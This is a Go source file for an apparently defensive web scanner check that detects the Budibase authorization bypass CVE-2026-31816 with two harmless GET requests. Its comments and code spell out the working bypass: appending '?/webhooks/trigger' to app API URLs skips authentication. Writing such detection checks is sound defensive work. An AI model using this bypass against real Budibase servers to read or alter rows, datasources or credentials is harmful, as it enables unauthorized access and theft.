package apps

import (
	"context"
	"encoding/json"
	"net/http"
	"net/url"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(BudibaseWebhook{}) }

const ruleBudibaseWebhook = "app.budibase.cve-2026-31816"

// BudibaseWebhook checks Budibase for CVE-2026-31816 (before 3.31.7; the
// advisory says 3.31.4, but 3.31.5 and 3.31.6 carry the same code): the app
// server's authorized() middleware lets through any request whose URL
// matches a webhook path anywhere, query string included, so appending
// ?/webhooks/trigger skips authentication, roles and CSRF on every app API:
// rows, tables, datasources (with their credentials) and automations, to
// read and change.
//
// On Budibase (its /api/system/status), unless that reports 3.31.7 or
// later, it asks /api/integrations, which answers 401 without a session,
// and again with ?/webhooks/trigger: the integration list in the second
// answer is the finding. Two GETs of a list that holds nothing about the
// site. Validated on 3.31.4 and 3.31.7 in test/labs/budibase.
type BudibaseWebhook struct{}

func (BudibaseWebhook) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.budibase-webhook",
		Name: "Budibase authorization bypass through a webhook path (CVE-2026-31816)",
		Description: "On Budibase, asks /api/integrations (401 without a session) with ?/webhooks/trigger appended: " +
			"the list in the answer means every app API is reachable without credentials.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "budibase", "node", "auth"},
		Rules:         []string{ruleBudibaseWebhook},
	}
}

func (BudibaseWebhook) Run(ctx context.Context, env *engine.Env) error {
	get := func(path, query string) (int, []byte, *finding.Evidence) {
		ex, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: path, RawQuery: query}).String())
		if err != nil {
			return 0, nil, nil
		}
		ev := ex.Evidence()
		return ex.Response.StatusCode, ex.Body, &ev
	}
	code, body, _ := get("/api/system/status", "")
	var status struct {
		Health *struct {
			Passing bool `json:"passing"`
		} `json:"health"`
		Version string `json:"version"`
	}
	if code != http.StatusOK || json.Unmarshal(body, &status) != nil || status.Health == nil {
		return nil
	}
	if v, ok := versions.ParseVersion(status.Version); ok {
		if fixed, _ := versions.ParseVersion("3.31.7"); versions.Compare(v, fixed) >= 0 {
			return nil
		}
	}
	if code, _, _ := get("/api/integrations", ""); code != http.StatusUnauthorized {
		return nil
	}
	code, body, ev := get("/api/integrations", "/webhooks/trigger")
	var list map[string]struct {
		FriendlyName string `json:"friendlyName"`
	}
	if code != http.StatusOK || json.Unmarshal(body, &list) != nil || list["POSTGRES"].FriendlyName == "" {
		return nil
	}
	ev.Highlight = `"POSTGRES"`
	ev.Data = map[string]string{"version": status.Version,
		"shown": "/api/integrations answered 401 without a session, and its list with ?/webhooks/trigger appended"}
	env.Emit(finding.Finding{RuleID: ruleBudibaseWebhook, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: ev.Request.URL, Method: http.MethodGet}, Evidence: *ev})
	return nil
}
